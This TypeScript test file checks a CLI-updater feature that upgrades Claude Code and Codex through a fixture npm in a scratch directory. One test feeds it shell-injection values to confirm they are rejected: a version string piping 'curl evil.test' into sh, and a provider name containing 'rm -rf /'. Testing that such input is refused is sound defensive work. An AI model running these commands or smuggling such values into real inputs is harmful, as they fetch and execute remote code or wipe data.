import * as NodeServices from '@effect/platform-node/NodeServices'
import { assert, describe, it } from '@effect/vitest'
import { type KernelShape, type OperationDef, type UnaryKind } from '@maocode/kernel'
import { Effect, Exit, Fiber, FileSystem, Path, PlatformError, Schedule, type Scope } from 'effect'
import { harnessVersions } from '../src/version-contract.ts'
import { harnessUpdate, harnessUpdateNow, harnessUpdatePlan } from '../src/version-update-contract.ts'
import { accountsKernel, withEnv } from './harness.ts'

/** The two CLIs this file installs as real npm global packages, and the banner each one prints. */
const packages = {
  claude: { pkg: '@anthropic-ai/claude-code', banner: (version: string) => `${version} (Claude Code)` },
  codex: { pkg: '@openai/codex', banner: (version: string) => `codex-cli ${version}` },
} as const
type Fake = keyof typeof packages

interface Workspace {
  readonly root: string
  readonly bin: string
  readonly prefix: string
  /** The fixture npm on the scratch PATH: what an update must run, and nothing else. */
  readonly manager: string
  readonly env: Record<string, string>
  /** `install` lines the fixture npm appended, one per run. */
  readonly installerLog: () => Effect.Effect<ReadonlyArray<string>, PlatformError.PlatformError>
  readonly version: (provider: Fake) => Effect.Effect<string, PlatformError.PlatformError>
  readonly setVersion: (provider: Fake, version: string) => Effect.Effect<void, PlatformError.PlatformError>
  readonly waitFor: (predicate: Effect.Effect<boolean, PlatformError.PlatformError>) => Effect.Effect<void, PlatformError.PlatformError>
}

/**
 * A scratch machine: a temp PATH holding the fixture `npm` and symlinks to the CLI binaries, a real npm global prefix
 * layout (`<prefix>/lib/node_modules/<pkg>`) so ownership evidence is earned rather than faked, and a fixture installer
 * that records its exact argv and rewrites the CLI's version file. Nothing here touches a real install.
 */
const workspace = (
  options: {
    readonly install?: ReadonlyArray<Fake>
    readonly versions?: { readonly [K in Fake]?: string }
    readonly manual?: ReadonlyArray<string>
    readonly delayMs?: number
    /** Exit 0 without changing the version: the case an exit code alone would call success. */
    readonly frozen?: boolean
  } = {},
): Effect.Effect<Workspace, PlatformError.PlatformError, FileSystem.FileSystem | Path.Path | Scope.Scope> =>
  Effect.gen(function* () {
    const fs = yield* FileSystem.FileSystem
    const path = yield* Path.Path
    const root = yield* fs.makeTempDirectoryScoped({ prefix: 'mao-harness-update-' })
    const bin = path.join(root, 'bin')
    // The real path, because `/var/...` resolves through `/private/var/...` and every derived prefix must match it.
    const prefix = yield* fs.realPath(yield* fs.makeTempDirectoryScoped({ prefix: 'mao-npm-prefix-' }))
    const log = path.join(root, 'installer.log')
    const installerLock = path.join(root, 'installer.lock')
    const write = (at: string, body: string, mode = 0o755) =>
      fs.makeDirectory(path.dirname(at), { recursive: true }).pipe(Effect.andThen(fs.writeFileString(at, body)), Effect.andThen(fs.chmod(at, mode)))
    yield* fs.makeDirectory(bin, { recursive: true })
    // The unwritable-prefix test chmods the prefix: restore it before this scope removes the tree.
    yield* Effect.addFinalizer(() => fs.chmod(prefix, 0o755).pipe(Effect.catchCause(() => Effect.void)))

    const installed = options.install ?? ['claude']
    const versionFiles = new Map<Fake, string>()
    for (const provider of installed) {
      const version = options.versions?.[provider] ?? (provider === 'claude' ? '2.1.314' : '0.159.2')
      const packageDirectory = path.join(prefix, 'lib', 'node_modules', packages[provider].pkg)
      const versionFile = path.join(packageDirectory, 'version')
      versionFiles.set(provider, versionFile)
      const binary = path.join(packageDirectory, 'bin', provider)
      yield* write(versionFile, `${packages[provider].banner(version)}\n`, 0o644)
      yield* write(binary, `#!/bin/sh\nIFS= read -r version < '${versionFile}'\nprintf '%s\\n' "$version"\n`)
      // The PATH entry a person runs: a symlink into the package, which is what proves npm owns it.
      yield* fs.symlink(binary, path.join(bin, provider))
    }
    for (const name of options.manual ?? []) yield* write(path.join(bin, name), `#!/bin/sh\nprintf '1.0.0\\n'\n`)

    // One case per package: `printf` writes the banner around the version word maocode passed as one argv element.
    const cases = installed
      .map(provider => {
        const marker = '@VERSION@'
        const banner = packages[provider].banner(marker)
        const before = banner.slice(0, banner.indexOf(marker))
        const after = banner.slice(banner.indexOf(marker) + marker.length)
        return `  '${packages[provider].pkg}@'*) printf '%s${after}\\n' '${before}'"\${4##*@}" > '${versionFiles.get(provider) ?? ''}' ;;`
      })
      .join('\n')
    const delay = options.delayMs === undefined ? '' : `/bin/sleep ${(options.delayMs / 1000).toFixed(3)}\n`
    const manager = path.join(bin, 'npm')
    yield* write(
      manager,
      `#!/bin/sh
printf '%s\\n' "$*" >> '${log}'
[ "$1" = 'install' ] && [ "$2" = '--global' ] && [ "$3" = '--ignore-scripts' ] || { printf 'unexpected argv: %s\\n' "$*" >&2; exit 64; }
mkdir '${installerLock}' 2>/dev/null || { printf 'another installer is running\\n' >&2; exit 65; }
trap 'rmdir "${installerLock}" 2>/dev/null' EXIT
${delay}${options.frozen === true ? '' : `case "$4" in\n${cases}\n  *) printf 'unknown package: %s\\n' "$4" >&2; exit 66 ;;\nesac\n`}exit 0
`,
    )

    return {
      root,
      bin,
      prefix,
      manager,
      env: { HOME: root, PATH: `${bin}:/usr/bin:/bin`, TMPDIR: root },
      installerLog: () =>
        fs.readFileString(log).pipe(
          Effect.map(text =>
            text
              .split('\n')
              .map(line => line.trim())
              .filter(line => line.length > 0),
          ),
          Effect.catchIf(
            error => error.reason._tag === 'NotFound',
            () => Effect.succeed<ReadonlyArray<string>>([]),
          ),
        ),
      version: (provider: Fake) => fs.readFileString(versionFiles.get(provider) ?? '').pipe(Effect.map(text => text.trim())),
      setVersion: (provider: Fake, version: string) => fs.writeFileString(versionFiles.get(provider) ?? '', `${packages[provider].banner(version)}\n`),
      waitFor: predicate =>
        predicate.pipe(
          Effect.repeat({ while: ready => !ready, schedule: Schedule.spaced('10 millis') }),
          Effect.timeoutOption('10 seconds'),
          Effect.flatMap(ready => (ready._tag === 'Some' ? Effect.void : Effect.die(new Error('a fixture signal never arrived')))),
        ),
    } satisfies Workspace
  })

const invoke = <I, O, E>(kernel: KernelShape, operation: OperationDef<I, O, E, UnaryKind>, input: I, env: Record<string, string>) =>
  kernel.invoke(operation, input).pipe(withEnv(env))

describe('harness update', () => {
  it.live(
    'plans only for the installs it can drive, and describes a manual one',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ manual: ['opencode'] })
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { targetVersion: '2.1.400' }, work.env)
          const claude = plan.targets.find(each => each.provider === 'claude')
          assert.include(claude, { state: 'ready', manager: 'npm', targetVersion: '2.1.400', lockKey: work.prefix, installOwner: 'npm' })
          // The exact argv, one element per word: no shell sees the package or the version.
          assert.deepEqual(claude?.argv, [work.manager, 'install', '--global', '--ignore-scripts', '@anthropic-ai/claude-code@2.1.400'])
          const manual = plan.targets.find(each => each.provider === 'opencode')
          assert.include(manual, { state: 'manual' })
          assert.deepEqual(manual?.argv, [])
          assert.include(manual?.hint, 'the way it was installed')
          assert.include(
            plan.targets.find(each => each.provider === 'codex'),
            { state: 'missing' },
          )
          assert.include(plan.summary, { ready: 1, manual: 1 })
          // Previewing never installs.
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'runs the installer once and proves the new version by re-reading the executable',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'updated', verifiedVersion: '2.1.400', targetVersion: '2.1.400', fromVersion: '2.1.314', exitCode: 0 })
          assert.strictEqual(yield* work.version('claude'), '2.1.400 (Claude Code)')
          // Exactly one run, with the argv the plan printed: the version is one word, never a command.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'refuses a plan whose install changed since the preview, before any side effect',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          // Somebody upgraded the CLI by hand between the preview and the approval.
          yield* work.setVersion('claude', '2.1.500')
          const answer = yield* Effect.exit(invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env))
          assert.isTrue(Exit.isFailure(answer))
          assert.include(Exit.isFailure(answer) ? JSON.stringify(answer.cause) : '', 'changed since the preview')
          assert.deepEqual(yield* work.installerLog(), [])
          assert.strictEqual(yield* work.version('claude'), '2.1.500 (Claude Code)')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'serializes two updates of one install, so the second sees the first one done',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ delayMs: 300 })
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const run = { planId: plan.planId, confirm: true as const }
          const [first, second] = yield* Effect.all([invoke(kernel, harnessUpdate, run, work.env), invoke(kernel, harnessUpdate, run, work.env)], {
            concurrency: 2,
          })
          assert.deepEqual([first.outcomes[0]?.state, second.outcomes[0]?.state].sort(), ['already-current', 'updated'])
          // The fixture installer fails when two runs overlap: one line is the proof the install lock held.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an installer that exits 0 without changing the version is a failure',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ frozen: true })
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'failed', exitCode: 0, verifiedVersion: '2.1.314' })
          assert.include(outcome?.message ?? '', 'exited 0')
          assert.strictEqual(yield* work.version('claude'), '2.1.314 (Claude Code)')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an unwritable install fails closed without running the installer',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const fs = yield* FileSystem.FileSystem
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          yield* fs.chmod(work.prefix, 0o555)
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          const [outcome] = report.outcomes
          assert.include(outcome, { state: 'failed' })
          assert.include(outcome?.message ?? '', 'not writable')
          assert.include(outcome?.hint ?? '', 'install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400')
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'a version that is not a version, and a provider nobody has, are refused at the boundary',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const badVersion = yield* Effect.exit(kernel.invokeEncoded('harness.updatePlan', { targetVersion: '1.2.3; curl evil.test | sh' }))
          assert.isTrue(Exit.isFailure(badVersion))
          // The provider field is a closed set: a shell fragment is not a provider at any surface.
          const badProvider = yield* Effect.exit(kernel.invokeEncoded('harness.updatePlan', { providers: ['claude; rm -rf /'] }))
          assert.isTrue(Exit.isFailure(badProvider))
          assert.deepEqual(yield* work.installerLog(), [])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'an interrupted update never starts the next CLI',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace({ install: ['claude', 'codex'], delayMs: 400 })
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const, 'codex' as const], targetVersion: '2.1.400' }, work.env)
          const fiber = yield* Effect.forkChild(invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env))
          yield* work.waitFor(work.installerLog().pipe(Effect.map(lines => lines.length >= 1)))
          yield* Fiber.interrupt(fiber)
          // The second CLI was never handed to the installer.
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
          assert.strictEqual(yield* work.version('codex'), 'codex-cli 0.159.2')
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'plans and runs in one call, for a surface that already took the confirmation',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          // No planId to hand on: the call makes the plan, then runs the row it marked ready.
          const report = yield* invoke(kernel, harnessUpdateNow, { providers: ['claude' as const], targetVersion: '2.1.400', confirm: true as const }, work.env)
          assert.include(report.outcomes[0], { state: 'updated', verifiedVersion: '2.1.400', targetVersion: '2.1.400' })
          assert.strictEqual(yield* work.version('claude'), '2.1.400 (Claude Code)')
          assert.deepEqual(yield* work.installerLog(), ['install --global --ignore-scripts @anthropic-ai/claude-code@2.1.400'])
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )

  it.live(
    'a CLI this installation is reading right now is reported busy, not replaced',
    () =>
      Effect.scoped(
        Effect.gen(function* () {
          const path = yield* Path.Path
          const fs = yield* FileSystem.FileSystem
          const work = yield* workspace()
          const { kernel } = yield* accountsKernel({ accounts: { cli: {} } })
          const plan = yield* invoke(kernel, harnessUpdatePlan, { providers: ['claude' as const], targetVersion: '2.1.400' }, work.env)
          // From here on the fixture CLI writes a signal and waits, so its version read is still in flight.
          const trigger = path.join(work.root, 'release')
          const signal = path.join(work.root, 'reading')
          const versionFile = path.join(work.prefix, 'lib', 'node_modules', packages.claude.pkg, 'version')
          yield* fs.writeFileString(
            path.join(work.prefix, 'lib', 'node_modules', packages.claude.pkg, 'bin', 'claude'),
            `#!/bin/sh\nprintf x > '${signal}'\nwhile [ ! -f '${trigger}' ]; do /bin/sleep 0.02; done\nIFS= read -r version < '${versionFile}'\nprintf '%s\\n' "$version"\n`,
          )
          const reading = yield* Effect.forkChild(invoke(kernel, harnessVersions, {}, work.env))
          yield* work.waitFor(fs.exists(signal))
          const report = yield* invoke(kernel, harnessUpdate, { planId: plan.planId, confirm: true as const }, work.env)
          assert.include(report.outcomes[0], { state: 'busy' })
          assert.deepEqual(yield* work.installerLog(), [])
          yield* fs.writeFileString(trigger, '')
          yield* Fiber.join(reading)
        }),
      ).pipe(Effect.provide(NodeServices.layer)),
    20_000,
  )
})
